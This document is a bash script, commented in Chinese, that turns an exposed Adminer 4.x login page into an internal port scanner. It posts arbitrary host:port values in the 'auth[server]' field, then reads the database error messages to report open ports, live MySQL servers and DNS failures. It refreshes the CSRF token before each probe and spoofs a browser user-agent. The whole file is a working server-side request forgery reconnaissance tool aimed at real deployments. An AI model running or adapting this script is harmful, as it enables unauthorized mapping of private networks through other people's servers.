#!/bin/bash
# Adminer 4.x 未认证 server-side request validation（auth[server] 任意 host:port → 内网端口探活）
# 用法: bash adminer_unauth_server_field_probe.sh https://TARGET/adminer.php host:port [host:port ...]
# 注意: 每轮只发少量探测；token 会随会话变化，失败就重新 GET。

set -u
BASE="${1:?usage: $0 <adminer_url> <host:port> [host:port ...]}"
shift
[ $# -eq 0 ] && { echo "need at least one host:port"; exit 1; }

UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36}"
JAR="$(mktemp)"; HTML="$(mktemp)"
trap 'rm -f "$JAR" "$HTML"' EXIT

echo "[*] GET $BASE"
curl -sS -k -A "$UA" -c "$JAR" "$BASE" -o "$HTML"
VER=$(grep -oE '<span class="version">[^<]+' "$HTML" | head -1 | sed 's/.*>//')
TOKEN=$(grep -oE 'name="token" value="[^"]+"' "$HTML" | head -1 | sed 's/.*value="//;s/"$//')
echo "[*] version=${VER:-unknown} token=${TOKEN:-NOT-FOUND}"
[ -z "${TOKEN:-}" ] && { echo "[-] no token: 不是 adminer 登录页 / 被 WAF 拦截 / 版本改了表单"; exit 2; }

probe() {
  local hp="$1"
  # 重新取一次 token，避免会话轮换导致假阴性
  curl -sS -k -A "$UA" -c "$JAR" -b "$JAR" "$BASE" -o "$HTML"
  TOKEN=$(grep -oE 'name="token" value="[^"]+"' "$HTML" | head -1 | sed 's/.*value="//;s/"$//')
  local out
  out=$(curl -sS -k -L -A "$UA" -b "$JAR" -c "$JAR" "$BASE" \
        --data-urlencode 'auth[driver]=server' \
        --data-urlencode "auth[server]=$hp" \
        --data-urlencode 'auth[username]=root' \
        --data-urlencode 'auth[password]=' \
        --data-urlencode 'auth[db]=' \
        --data-urlencode "token=$TOKEN" 2>&1)
  local verdict
  verdict=$(printf '%s' "$out" | grep -oE 'MySQL server has gone away|Connection refused|Access denied for user[^<]*|Unknown MySQL server host[^<]*|Can.t connect[^<]*|Too many connections' | head -1)
  case "$verdict" in
    "MySQL server has gone away")  echo "[+] $hp  TCP-OPEN   (non-MySQL service or no handshake)" ;;
    "Connection refused")          echo "[-] $hp  CLOSED     (negative control)" ;;
    "Access denied for user"*)     echo "[+] $hp  MYSQL-ALIVE ($verdict)" ;;
    "Unknown MySQL server host"*)  echo "[?] $hp  DNS-FAIL   ($verdict)" ;;
    *)                             echo "[?] $hp  no-signal  (token/sid rotated, WAF, or server field disabled)" ;;
  esac
  sleep 1
}

for hp in "$@"; do probe "$hp"; done
